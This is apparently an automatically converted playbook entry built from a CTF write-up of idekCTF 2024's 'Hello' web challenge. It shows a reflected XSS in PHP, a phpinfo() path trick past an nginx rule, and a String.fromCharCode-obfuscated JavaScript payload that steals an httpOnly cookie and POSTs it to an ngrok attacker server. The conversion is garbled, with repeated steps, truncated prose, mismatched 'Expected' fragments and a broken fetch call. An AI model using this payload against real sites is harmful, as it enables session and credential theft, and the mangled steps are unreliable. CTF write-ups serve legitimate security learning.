---
id: challenge-hello-d93631
name: Hello
description: Solved by: @siunam, @colonneil 161 solves / 135 points Author: @Abdelhameed Ghazy Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆
category: web
triggers: [hello, xss, idekctf 2024]
tools: [python, file, docker]
artifacts: [.gz, .tar, .yml, .conf]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-64f7aaa85a97
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Hello

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-64f7aaa85a97.json` (`TECH-BA3AD6A6D77A095D`)
**Source validation:** `imported`

## When to use

- Hello
- xss
- IdekCTF 2024

## Steps

### 1. Enumeration

Index page: Huh, it seems empty. Let's read this web application's source code and figure out why it has no content. In this challenge, we can download a file: After reading the source code, we have the following findings: 1. This web application is written in PHP and uses Nginx for the HTTP server. 2. The Nginx configuration file contains a rule that denies all users except 127.0.0.1. Let's dive deeper! First off, what's our objective in this challenge? Where's the flag? In attachments/bot.js,

```bash
┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|13:53:13(HKT)]
└> file idek-hello.tar.gz
idek-hello.tar.gz: gzip compressed data, was "idek-hello.tar", max compression, original size modulo 2^32 30720
┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|13:53:15(HKT)]
└> tar xvzf idek-hello.tar.gz
attachments/
attachments/bot.js
attachments/docker-compose.yml
attachments/hello/
attachments/hello/Dockerfile
attachments/hello/init.sh
attachments/hello/nginx.conf
attachments/hello/src/
attachments/hello/src/index.php
attachments/hello/src/info.php
```

**Expected:** let puppeteer; const { parseArgs } = require("util"); const options = { CHALLENGE_ORIGIN: { type: "string", short: "c", default: "http://localhost:1337" } }; let { values: { CHALLENGE_ORIGIN }, positionals: [ TARGET_URL ] } = parseArgs({ args: process.argv.slice(2), options, strict: false }); [...] puppeteer = require("puppeteer"); const sleep = d => new Promise(r => setTimeout(r, d)); const visit = async () => { let browser; try { browser = await puppeteer.launch({ headless: true, pipe: true, a

### 2. Hunting For XSS

Now, let's find a client-side vulnerability! In attachments/hello/src/index.php, we can see there's a very common pitfall of XSS vulnerability in PHP: As you can see, this PHP script takes a GET parameter name and prints our parameter's value. Note: In variable $name, it grabs the first 23 characters of our parameter's value. However, this variable is not used in any way, so it's completely obsolete. Hmm... I wonder if the function Enhanced_Trim sanitizes/HTML entity encodes our input or not. If

```bash
function Enhanced_Trim($inp) {
    $trimmed = array("\r", "\n", "\t", "/", " ");
    return str_replace($trimmed, "", $inp);
}
```

### 3. Hunting For XSS (command 2)

Now, let's find a client-side vulnerability! In attachments/hello/src/index.php, we can see there's a very common pitfall of XSS vulnerability in PHP: As you can see, this PHP script takes a GET parameter name and prints our parameter's value. Note: In variable $name, it grabs the first 23 characters of our parameter's value. However, this variable is not used in any way, so it's completely obsolete. Hmm... I wonder if the function Enhanced_Trim sanitizes/HTML entity encodes our input or not. If Documented artifact:

### 4. Bypassing Cookie Attribute `httpOnly`

Now that we found the reflected XSS vulnerability, we'll need to steal the bot's cookie FLAG. In attachments/bot.js, we talked about the bot's cookie FLAG attribute httpOnly is set to true. Hmm... How can we bypass that? If we look at PHP script attachments/hello/src/info.php, it uses built-in function phpinfo() to output information about PHP's configuration: In this function, it also contains the details of the client, such as request header User-Agent, request parameters, cookies, and more. W

**Expected:** ┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|16:58:22(HKT)] └> echo -n '' > phpinfo.php ┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|16:58:57(HKT)] └> php -S 0.0.0.0:80 phpinfo.php [Mon Aug 19 16:59:03 2024] PHP 8.2.21 Development Server (http://0.0.0.0:80) started ... [...] http { [...] server { listen 80; server_name localhost; [...] location = /info.php { allow 127.0.0.1; deny all; } location ~ \.php$ { root /usr/share/nginx/html; fastcgi_param SCRIPT_FILENAME 

### 5. Exploitation

Armed with the above information, we can exfiltrate the bot's FLAG cookie via two steps: 1. Send a GET request to /info.php/.php to retrieve the cookie's value. 2. Send a request with the FLAG cookie to our attacker server. Before we do that, in the Enhanced_Trim function, it also replaces the character /, which means we'll need to work around for the URLs. To do so, we can base64 encode and decode our payload, then use the JavaScript eval function to execute our payload. Alternatively, we can u

```bash
// http://idek-hello.chal.idek.team:1337/info.php/.php
const targetUrl = String.fromCharCode(104, 116, 116, 112, 58, 47, 47, 105, 100, 101, 107, 45, 104, 101, 108, 108, 111, 46, 99, 104, 97, 108, 46, 105, 100, 101, 107, 46, 116, 101, 97, 109, 58, 49, 51, 51, 55, 47, 105, 110, 102, 111, 46, 112, 104, 112, 47, 46, 112, 104, 112);
// https://aaa-123-456-789-123.ngrok-free.app
const attackerUrl = String.fromCharCode(104, 116, 116, 112, 115, 58, 47, 47, 97, 97, 97, 45, 49, 50, 51, 45, 52, 53, 54, 45, 55, 56, 57, 45, 49, 50, 51, 46, 110, 103, 114, 111, 107, 45, 102, 114, 101, 101, 46, 97, 112, 112);

fetch(targetUrl, {
        credentials: 'include'
    })
    .then(response => response.text())
    .then(data =>
        fetch(attackerUrl), {
            method: 'POST',
            body: JSON.stringify({
                text: data
            })
        }
    );
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|18:03:25(HKT)] └> ngrok http 80 [...] Forwarding https://0c59-{REDACTED}.ngrok-free.app -> http://localhost:80 [...] ... ┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|18:02:58(HKT)] └> python3 solve.py -a https://0c59-{REDACTED}.ngrok-free.app [*] Send the following payload to the admin bot: http://idek-hello.chal.idek.team:1337/?name= response.text()).then(data => fetch(String.fromCharCode(104,116,116,112,115,58,47,47,4

### 6. Exploitation (command 2)

Armed with the above information, we can exfiltrate the bot's FLAG cookie via two steps: 1. Send a GET request to /info.php/.php to retrieve the cookie's value. 2. Send a request with the FLAG cookie to our attacker server. Before we do that, in the Enhanced_Trim function, it also replaces the character /, which means we'll need to work around for the URLs. To do so, we can base64 encode and decode our payload, then use the JavaScript eval function to execute our payload. Alternatively, we can u

```bash
fetch(String.fromCharCode(104,116,116,112,58,47,47,105,100,101,107,45,104,101,108,108,111,46,99,104,97,108,46,105,100,101,107,46,116,101,97,109,58,49,51,51,55,47,105,110,102,111,46,112,104,112,47,46,112,104,112),{credentials:'include'}).then(response => response.text()).then(data => fetch(String.fromCharCode(104,116,116,112,115,58,47,47,97,97,97,45,49,50,51,45,52,53,54,45,55,56,57,45,49,50,51,46,110,103,114,111,107,45,102,114,101,101,46,97,112,112),{method:'POST',body:JSON.stringify({text:data})}));
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|18:03:25(HKT)] └> ngrok http 80 [...] Forwarding https://0c59-{REDACTED}.ngrok-free.app -> http://localhost:80 [...] ... ┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|18:02:58(HKT)] └> python3 solve.py -a https://0c59-{REDACTED}.ngrok-free.app [*] Send the following payload to the admin bot: http://idek-hello.chal.idek.team:1337/?name= response.text()).then(data => fetch(String.fromCharCode(104,116,116,112,115,58,47,47,4

### 7. Exploitation (command 3)

Armed with the above information, we can exfiltrate the bot's FLAG cookie via two steps: 1. Send a GET request to /info.php/.php to retrieve the cookie's value. 2. Send a request with the FLAG cookie to our attacker server. Before we do that, in the Enhanced_Trim function, it also replaces the character /, which means we'll need to work around for the URLs. To do so, we can base64 encode and decode our payload, then use the JavaScript eval function to execute our payload. Alternatively, we can u Documented artifact: http://idek-hello.chal.idek.team:1337/?name= response.text()).then(data => fetch(String.fromCharCode(104,116,116,112,115,58,47,47,97,97,97,45,49,50,51,45,52,53,54,45,55,56,57,45,49,50,51,46,110,103,114,111,107,45,102,114,101,101,46,97,112,112),{method:'POST',body:JSON.stringify({text:data})}));">

**Expected:** ┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|18:03:25(HKT)] └> ngrok http 80 [...] Forwarding https://0c59-{REDACTED}.ngrok-free.app -> http://localhost:80 [...] ... ┌[siunam♥Mercury]-(~/ctf/idekCTF-2024/web/Hello)-[2024.08.19|18:02:58(HKT)] └> python3 solve.py -a https://0c59-{REDACTED}.ngrok-free.app [*] Send the following payload to the admin bot: http://idek-hello.chal.idek.team:1337/?name= response.text()).then(data => fetch(String.fromCharCode(104,116,116,112,115,58,47,47,4

## Placeholders to review

`HKT`, `POST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
